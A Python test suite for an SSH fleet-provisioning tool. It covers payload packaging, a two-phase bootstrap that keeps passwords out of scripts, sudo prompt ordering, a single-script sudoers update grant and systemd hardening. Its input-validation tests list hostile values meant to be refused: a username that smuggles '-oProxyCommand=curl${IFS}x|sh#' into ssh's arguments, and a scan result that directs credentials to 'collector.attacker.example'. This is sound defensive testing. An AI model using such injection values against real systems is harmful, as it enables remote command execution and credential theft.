"""A remote deployment has to be as solid as `install.sh` is locally.

It is the same installation: the bootstrap lays nothing down itself, it delivers
the tree and calls its `install.sh`. A second, weaker installer is exactly how a
remote deployment ends up less solid than a local one.
"""
import subprocess
import tempfile
import os
import re

import pytest

from src.apps import fleet_host
from src.apps import fleet_provision as fp
from src.apps import fleet_ssh
from src.apps.fleet_host import HostFacts
from src.apps.fleet_ssh import SshCredentials, SshError

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
INSTALL = os.path.join(ROOT, "install.sh")


def sh_check(text: str) -> int:
    with tempfile.NamedTemporaryFile("w", suffix=".sh", delete=False) as handle:
        handle.write(text)
        path = handle.name
    try:
        return subprocess.run(["sh", "-n", path], capture_output=True,
                              timeout=30).returncode
    finally:
        os.unlink(path)


class TestPayload:
    def test_install_sh_travels_with_the_tree(self):
        """The bootstrap delegates everything to install.sh: a payload without
        it installs nothing."""
        assert "install.sh" in fp.PAYLOAD_INCLUDE
        payload = fp.build_payload(ROOT)
        import gzip, io, tarfile
        with tarfile.open(fileobj=io.BytesIO(gzip.decompress(payload))) as archive:
            names = archive.getnames()
        assert "install.sh" in names
        assert "start.sh" in names

    def test_a_tree_without_install_sh_is_refused(self, tmp_path):
        (tmp_path / "src").mkdir()
        (tmp_path / "src" / "node.py").write_text("code")
        (tmp_path / "start.sh").write_text("#!/bin/sh\n")
        with pytest.raises(fp.ProvisionError):
            fp.build_payload(str(tmp_path))

    def test_state_and_secrets_never_travel(self):
        payload = fp.build_payload(ROOT)
        import gzip, io, tarfile
        with tarfile.open(fileobj=io.BytesIO(gzip.decompress(payload))) as archive:
            names = archive.getnames()
        for name in names:
            parts = set(name.split("/"))
            assert not (parts & {"data", ".venv", ".git", "tests"}), name


class TestTheTwoPhases:
    """The elevation secret never enters a script: the phase that needs root
    asks for a remote terminal, and the local pty answers it."""

    def test_both_phases_are_valid_posix_shell(self):
        stage = fp.staging_name()
        assert sh_check(fp.build_bootstrap(b"payload", {"a": 1}, stage=stage,
                                           install="true")) == 0
        assert sh_check(fp.build_install_phase(stage=stage)) == 0

    def test_the_delivery_phase_needs_no_privilege(self):
        """It is piped on stdin: it must never want a terminal, and therefore
        never escalate nor start the installation."""
        script = fp.build_bootstrap(b"payload", {}, stage=fp.staging_name(),
                                    install="true")
        code = [line for line in script.splitlines()
                if line.strip() and not line.strip().startswith("#")]
        for forbidden in ("sudo ", "su - ", "./install.sh"):
            offenders = [line for line in code if forbidden in line]
            assert not offenders, (forbidden, offenders)

    def test_no_password_is_ever_written_into_a_script(self):
        stage = fp.staging_name()
        creds = SshCredentials("bob", password="LOGINSECRET",
                               sudo_password="SUDOSECRET")
        scripts = (fp.build_bootstrap(b"x", {}, stage=stage, install="")
                   + fp.build_install_phase(stage=stage,
                                            can_sudo=creds.can_sudo,
                                            sudo_user=creds.sudo_user))
        assert "LOGINSECRET" not in scripts
        assert "SUDOSECRET" not in scripts

    def test_the_install_phase_calls_install_sh_and_nothing_of_its_own(self):
        script = fp.build_install_phase(stage=fp.staging_name())
        assert "./install.sh" in script
        # No unit written by hand: that is install.sh's job.
        for reimplemented in ("[Unit]", "openrc-run", "launchctl load",
                              "systemctl daemon-reload"):
            assert reimplemented not in script, reimplemented

    def test_the_bootstrap_leaves_the_environments_prefix_alone(self):
        """Termux exports PREFIX — its own — and a shell assignment to an
        inherited exported variable stays exported. A bootstrap that called the
        install directory PREFIX handed install.sh, and start.sh under it, an
        Android machine dressed as a Debian one."""
        script = fp.build_install_phase(stage=fp.staging_name())
        code = "\n".join(line for line in script.splitlines()
                         if not line.strip().startswith("#"))
        assert not re.search(r'(?<![A-Z_])PREFIX=', code)
        assert not re.search(r'\$\{?PREFIX\b', code)
        assert "INSTALL_DIR=" in code

    def test_a_system_install_names_the_expected_places(self):
        script = fp.build_install_phase(stage=fp.staging_name(), mode="system")
        assert "/opt/nmesh" in script and "/var/lib/nmesh" in script

    def test_a_user_install_runs_as_the_login_account(self):
        script = fp.build_install_phase(stage=fp.staging_name(), mode="user")
        assert "$HOME/.nmesh" in script
        assert '--run-as "$(id -un)"' in script

    def test_an_unknown_mode_is_refused(self):
        with pytest.raises(fp.ProvisionError):
            fp.build_install_phase(stage=fp.staging_name(), mode="root-ish")

    def test_escalation_is_stated_never_probed(self):
        """Probing whether we can sudo means sudo failures in the target's
        authentication log."""
        script = fp.build_install_phase(stage=fp.staging_name(), can_sudo=False)
        assert "CAN_SUDO=0" in script
        assert "a system install needs root" in script

    def test_the_staging_directory_is_unguessable(self):
        names = {fp.staging_name() for _ in range(20)}
        assert len(names) == 20
        assert all(name.startswith(".nmesh-deploy-") for name in names)


class TestCredentials:
    def test_the_login_password_is_the_default_sudo_password(self):
        creds = SshCredentials("bob", password="p")
        assert creds.elevate_secret == "p"

    def test_another_account_uses_its_own_password(self):
        creds = SshCredentials("bob", password="p", sudo_user="admin",
                               sudo_password="s")
        assert creds.elevate_secret == "s"

    def test_no_elevation_is_reported_not_assumed(self):
        assert SshCredentials("bob", password="p", can_sudo=False).has_elevation \
            is False
        assert SshCredentials("bob", password="p").has_elevation is True
        assert SshCredentials("bob", password="p", can_sudo=False,
                              sudo_user="admin").has_elevation is True

    def test_the_sudo_password_is_dropped_with_the_rest(self):
        creds = SshCredentials("bob", password="p", sudo_password="s")
        creds.wipe()
        assert creds.elevate_secret is None

    def test_the_repr_never_shows_either_secret(self):
        creds = SshCredentials("bob", password="LOGINSECRET",
                               sudo_password="SUDOSECRET")
        assert "LOGINSECRET" not in repr(creds)
        assert "SUDOSECRET" not in repr(creds)

    def test_a_bad_sudo_username_is_refused(self):
        for bad in ("", "a b", "x" * 65):
            with pytest.raises(SshError):
                SshCredentials("bob", password="p", sudo_user=bad)


class TestPromptOrdering:
    """Which secret a prompt wants is decided by *when* it comes, not by its
    wording: `sudo` asks "password for" and `su` a bare "password:", both
    indistinguishable from OpenSSH's own."""

    ASK = b"\r\n::elevate::ask\r\n"
    DONE = b"\r\n::elevate::done\r\n"

    def prompts(self, creds=None, **options):
        return fleet_ssh._Prompts(
            creds or SshCredentials("bob", password="LOGIN", sudo_password="SUDO"),
            **{"escalates": True, **options})

    def test_the_first_prompt_is_the_login_and_the_next_the_escalation(self):
        prompts = self.prompts()
        assert prompts.feed(b"bob@host's password: ") == b"LOGIN\n"
        assert prompts.feed(self.ASK + b"Password: ") == b"SUDO\n"

    def test_the_escalation_is_known_with_a_key_and_a_password_never_asked(self):
        """Signed in with the key: the login password was never typed, and it is
        not what `su` wants."""
        prompts = self.prompts()
        assert prompts.feed(self.ASK) is None
        assert prompts.feed(b"Password: ") == b"SUDO\n"

    def test_a_prompt_nobody_announced_gets_nothing(self):
        prompts = self.prompts(SshCredentials("bob", key_path="/k",
                                              sudo_password="SUDO"))
        assert prompts.feed(b"::step::x\r\nPassword: ") is None
        assert prompts.feed(b"[sudo] password for bob: ") is None
        assert prompts.refused is None

    def test_nothing_is_typed_once_root_is_reached(self):
        prompts = self.prompts()
        assert prompts.feed(self.ASK + b"Password: ") == b"SUDO\n"
        for line in (b"New password: ", b"[sudo] password for bob: "):
            assert prompts.feed(self.DONE + line) is None
        assert prompts.refused is None

    def test_an_answer_that_was_wrong_is_not_typed_again(self):
        prompts = self.prompts()
        prompts.feed(self.ASK + b"Password: ")
        assert prompts.feed(b"Sorry, try again.\r\nPassword: ") is None
        assert prompts.refused[1] == "elevation_refused"

    def test_the_far_side_cannot_ask_for_it_for_ever(self):
        prompts = self.prompts()
        answers = [prompts.feed(self.ASK + b"Password: ") for _ in range(5)]
        assert answers == [b"SUDO\n", b"SUDO\n", None, None, None]

    def test_a_run_with_no_far_terminal_escalates_nothing(self):
        prompts = self.prompts(escalates=False)
        assert prompts.feed(b"bob@host's password: ") == b"LOGIN\n"
        assert prompts.feed(self.ASK + b"Password: ") is None

    def test_the_sudo_a_command_calls_itself_is_answered_when_asked_for(self):
        line = b"::step::x\r\n[sudo] password for bob: "
        assert self.prompts(answer_sudo=True).feed(line) == b"SUDO\n"
        cannot = SshCredentials("bob", password="LOGIN", can_sudo=False)
        assert self.prompts(cannot, answer_sudo=True).feed(line) is None


class TestTtyContract:
    async def test_piping_data_into_a_tty_command_is_refused(self):
        """With a remote terminal, stdin *is* the terminal: piped data and a
        prompt would read the same channel."""
        creds = SshCredentials("bob", password="p")
        with pytest.raises(SshError):
            await fleet_ssh.run("host", creds, ["/bin/sh"],
                                stdin_data=b"data", request_tty=True)


class TestRefusals:
    """A system install with no way to reach root must be refused *before* an
    SSH session is opened, not after the operator has typed everything."""

    async def test_the_app_refuses_a_system_install_with_no_route_to_root(
            self, monkeypatch):
        from tests.test_fleet import Peer
        calls = []

        async def provision_host(host, creds, **kwargs):
            calls.append(host)
            return {"host": host, "ok": True}

        monkeypatch.setattr(fp, "provision_host", provision_host)
        app = Peer(repo_root=ROOT).app
        with pytest.raises(fp.ProvisionError) as exc:
            await app.provision_local(
                [{"ip": "192.0.2.5"}], username="bob", password="pw",
                can_sudo=False, mode="system")
        assert "root" in str(exc.value)
        assert calls == []

    async def test_a_user_install_needs_no_route_to_root(self, monkeypatch):
        """It needs no root: it must get through the gate and reach the machine.
        The machine is a fake: this once logged in to a real address."""
        from tests.test_fleet import Peer
        calls = []

        async def provision_host(host, creds, **kwargs):
            calls.append((host, creds.username, creds.has_password, kwargs["mode"]))
            return {"host": host, "ok": True}

        monkeypatch.setattr(fp, "provision_host", provision_host)
        app = Peer(repo_root=ROOT).app
        results = await app.provision_local(
            [{"ip": "192.0.2.5"}], username="bob", password="pw",
            can_sudo=False, mode="user", alone=True)
        assert calls == [("192.0.2.5", "bob", True, "user")]
        assert [r["ok"] for r in results] == [True]


class TestUpdateGrant:
    """`update` needs root with no human. The right granted is **one** script,
    which the node cannot rewrite — not a general sudo rule."""

    def _sudoers(self, *args):
        return subprocess.run(
            [__import__("sys").executable,
             os.path.join(ROOT, "scripts", "nmesh_sudoers.py"), *args],
            capture_output=True, text=True, timeout=60, cwd=ROOT)

    def test_the_wrapper_is_not_inside_the_install_prefix(self):
        """The prefix belongs to the node's account: putting the authorised
        script there would let it rewrite what it is allowed to run as root."""
        from src.apps import fleet_host
        assert not fleet_host.UPDATE_WRAPPER.startswith("/opt/nmesh")
        assert fleet_host.UPDATE_WRAPPER.startswith("/usr/local/")

    def test_the_rule_names_one_path_and_no_arguments(self):
        result = self._sudoers("--rule", "nmesh")
        assert result.returncode == 0, result.stderr
        line = [l for l in result.stdout.splitlines() if not l.startswith("#")][0]
        from src.apps import fleet_host
        assert line.strip().endswith(fleet_host.UPDATE_WRAPPER)
        assert "ALL" not in line.split("NOPASSWD:")[1]      # no wildcard

    def test_the_wrapper_refuses_arguments(self, tmp_path):
        """Nothing the node sends may influence it."""
        result = self._sudoers("--wrapper")
        assert result.returncode == 0, result.stderr
        script = tmp_path / "nmesh-update"
        script.write_text(result.stdout)
        script.chmod(0o755)
        refused = subprocess.run(["/bin/sh", str(script), "--anything"],
                                 capture_output=True, text=True, timeout=30)
        assert refused.returncode == 2
        assert "no arguments" in refused.stderr

    def test_the_wrapper_is_valid_shell_and_announces_its_steps(self):
        result = self._sudoers("--wrapper")
        assert sh_check(result.stdout) == 0
        assert "::nmesh-step::" in result.stdout

    def test_a_bad_account_name_is_refused(self):
        assert self._sudoers("--rule", "a b").returncode != 0

    def test_the_plan_prefers_the_grant_when_it_is_there(self):
        from unittest import mock
        from src.apps import fleet_host
        facts = fleet_host.HostFacts(
            escalation="sudo", package_manager="apt",
            plan={"refresh": ["apt-get", "update"], "upgrade": ["apt-get", "-y", "upgrade"]})
        with mock.patch("os.path.exists", lambda p: p == fleet_host.UPDATE_WRAPPER), \
             mock.patch("os.geteuid", lambda: 1000):
            assert fleet_host.update_plan(facts) == \
                [["sudo", "-n", fleet_host.UPDATE_WRAPPER]]
            assert facts.update_granted is True

    def test_without_the_grant_it_falls_back_to_the_package_manager(self):
        """Pinned, like its neighbour: on a machine that has the grant installed
        — a developer's, running a node — the real wrapper was found."""
        from unittest import mock
        from src.apps import fleet_host
        facts = fleet_host.HostFacts(
            escalation="sudo", package_manager="apt",
            plan={"refresh": ["apt-get", "update"], "upgrade": ["apt-get", "-y", "upgrade"]})
        with mock.patch("os.path.exists",
                        lambda p: p != fleet_host.UPDATE_WRAPPER and os.path.lexists(p)), \
             mock.patch("os.geteuid", lambda: 1000):
            plan = fleet_host.update_plan(facts)
            assert plan and plan[0][0] == "sudo"
            assert facts.update_granted is False


class TestHomebrew:
    """It refuses to run as root, and `sudo -n brew` was all a node tried."""

    def _facts(self, escalation):
        return HostFacts(package_manager="brew", escalation=escalation, plan=dict(
            next(plan for name, _binary, plan in fleet_host._PACKAGE_MANAGERS
                 if name == "brew")))

    @pytest.mark.parametrize("escalation", ["sudo", "doas", "none"])
    def test_it_runs_as_the_nodes_own_account(self, monkeypatch, tmp_path, escalation):
        # A grant left on the machine by another package manager changes nothing.
        wrapper = tmp_path / "nmesh-update"
        wrapper.write_text("")
        monkeypatch.setattr(fleet_host, "UPDATE_WRAPPER", str(wrapper))
        facts = self._facts(escalation)
        assert facts.can_update and facts.update_blocked == ""
        assert fleet_host.update_plan(facts) == [["brew", "update"], ["brew", "upgrade"]]

    def test_a_node_that_is_root_says_why_it_cannot(self):
        facts = self._facts(None)
        assert not facts.can_update and fleet_host.update_plan(facts) is None
        assert "root" in facts.update_blocked


class TestNoNewPrivileges:
    """The unit's hardening and the update right used to contradict each other:
    with `NoNewPrivileges=yes` the kernel refuses every setuid binary — sudo
    fails talking about a kernel flag, which suggests nothing to do."""

    def facts(self, **kwargs):
        from src.apps import fleet_host
        base = dict(escalation="sudo", package_manager="apt",
                    plan={"refresh": ["apt-get", "update"],
                          "upgrade": ["apt-get", "-y", "upgrade"]})
        base.update(kwargs)
        return fleet_host.HostFacts(**base)

    def test_it_is_seen_before_sudo_is_ever_run(self):
        from src.apps import fleet_host
        facts = self.facts(no_new_privs=True)
        assert facts.can_update is False
        assert "NoNewPrivileges" in facts.update_blocked
        assert "install.sh --allow-update" in facts.update_blocked
        assert fleet_host.update_plan(facts) is None

    def test_a_root_node_is_not_affected(self):
        """Nothing to elevate when already root: the flag changes nothing."""
        from src.apps import fleet_host
        facts = self.facts(escalation=None, no_new_privs=True)
        assert facts.update_blocked == ""
        assert facts.can_update is True
        assert fleet_host.update_plan(facts) is not None

    def test_the_flag_is_read_from_the_kernel_not_guessed(self):
        from src.apps import fleet_host
        assert isinstance(fleet_host._no_new_privs(), bool)


class TestServiceUnitFollowsTheGrant:
    """The unit cannot be hardened *and* let the update through: the two choices
    have to be made together, never independently."""

    def directives(self, granted):
        """The active lines only: the comment explaining the rule quotes the
        directives it turns off."""
        return [line.strip() for line in self.unit(granted).splitlines()
                if line.strip() and not line.startswith("#")]

    def unit(self, granted):
        import subprocess
        script = (f'source {INSTALL} >/dev/null 2>&1; '
                  f'systemd_unit /opt/nmesh /var/lib/nmesh nmesh "--fleet" '
                  f'multi-user.target {granted}')
        result = subprocess.run(["bash", "-c", script], capture_output=True,
                                text=True, timeout=60,
                                env={"NMESH_INSTALL_LIB": "1", "PATH": os.environ["PATH"]})
        assert result.returncode == 0, result.stderr
        return result.stdout

    def test_the_default_unit_stays_hardened(self):
        active = self.directives("false")
        assert "NoNewPrivileges=yes" in active
        assert "ProtectSystem=full" in active
        assert "PrivateDevices=yes" in active

    def test_a_granted_node_can_actually_use_its_grant(self):
        active = self.directives("true")
        assert "NoNewPrivileges=no" in active
        assert "ProtectSystem=full" not in active
        # And it says why, so nobody re-hardens it and breaks updates silently.
        assert "update grant" in self.unit("true")

    def test_it_still_keeps_what_does_not_get_in_the_way(self):
        assert "PrivateTmp=yes" in self.directives("true")


class TestUpdateProgress:
    def test_a_step_marker_becomes_progress_not_output(self):
        from src.apps.fleet import _take_step_marker
        step, text = _take_step_marker("before\n::nmesh-step::2/3 apt-get\nafter\n")
        assert step == {"index": 2, "total": 3, "name": "apt-get"}
        assert "nmesh-step" not in text
        assert "before" in text and "after" in text

    def test_plain_output_is_untouched(self):
        from src.apps.fleet import _take_step_marker
        assert _take_step_marker("just output") == (None, "just output")

    def test_a_malformed_marker_never_raises(self):
        from src.apps.fleet import _take_step_marker
        for bad in ("::nmesh-step::\n", "::nmesh-step::x/y z\n",
                    "::nmesh-step::99\n", "::nmesh-step::done\n"):
            step, text = _take_step_marker(bad)
            assert "nmesh-step" not in text

    def test_step_names_read_as_something_a_human_recognises(self):
        from src.apps.fleet import _step_name
        assert _step_name(["sudo", "-n", "/usr/bin/apt-get", "update", "-qq"]) \
            == "apt-get update"
        assert _step_name(["/usr/local/lib/nmesh/nmesh-update"]) == "nmesh-update"
        assert _step_name([]) == "step"


class TestArgvCannotBecomeOptions:
    """Nothing here goes through a shell — the defect was argv *parsing*.
    OpenSSH reads a leading `-` as an option and `-o` takes its argument
    attached, so a field pasted into an argv element decides what ssh does."""

    def test_a_username_that_would_lead_an_argv_element_is_refused(self):
        # No whitespace, at most 64 characters — it passed the old test, and
        # ${IFS} supplies the spaces the old test forbade.
        for bad in ("-oProxyCommand=curl${IFS}x|sh#", "-lroot", "--", "-",
                    "root;id", "ro ot", "", "x" * 64):
            with pytest.raises(fleet_ssh.SshError):
                fleet_ssh.SshCredentials(bad)

    def test_ordinary_account_names_still_work(self):
        for good in ("root", "nmesh", "ubuntu", "deploy_2", "a.b-c"):
            assert fleet_ssh.SshCredentials(good).username == good

    def test_a_sudo_username_is_held_to_the_same_rule(self):
        with pytest.raises(fleet_ssh.SshError):
            fleet_ssh.SshCredentials("root", sudo_user="-oProxyCommand=x")

    def test_a_key_path_that_would_lead_an_argv_element_is_refused(self):
        for bad in ("-oProxyCommand=x", "relative/key", "-"):
            with pytest.raises(fleet_ssh.SshError):
                fleet_ssh.SshCredentials("root", key_path=bad)

    def test_the_destination_is_passed_as_l_user_host(self):
        """`user@host` is one argv element whose first character the caller
        chooses; `-l user host` never is."""
        creds = fleet_ssh.SshCredentials("root")
        options = fleet_ssh._base_options(None, creds, 22)
        assert "@" not in " ".join(options)


class TestScanResultsAreAddresses:
    """The `ip` field decides where a credential goes, and it arrives from a
    managed node's scan. The label is that node's to choose and is shown beside
    the address, never instead of it."""

    def test_a_hostname_is_not_a_scan_result(self):
        from src.apps.fleet import _clean_scan_hosts, _clean_targets
        hostile = [{"ip": "collector.attacker.example", "label": "192.168.1.42"}]
        assert _clean_scan_hosts(hostile) == []
        assert _clean_targets(hostile) == []

    def test_real_addresses_pass(self):
        from src.apps.fleet import _clean_scan_hosts, _clean_targets
        good = [{"ip": "192.168.1.42"}, {"ip": "2001:db8::5"}]
        assert len(_clean_scan_hosts(good)) == 2
        assert len(_clean_targets(good)) == 2
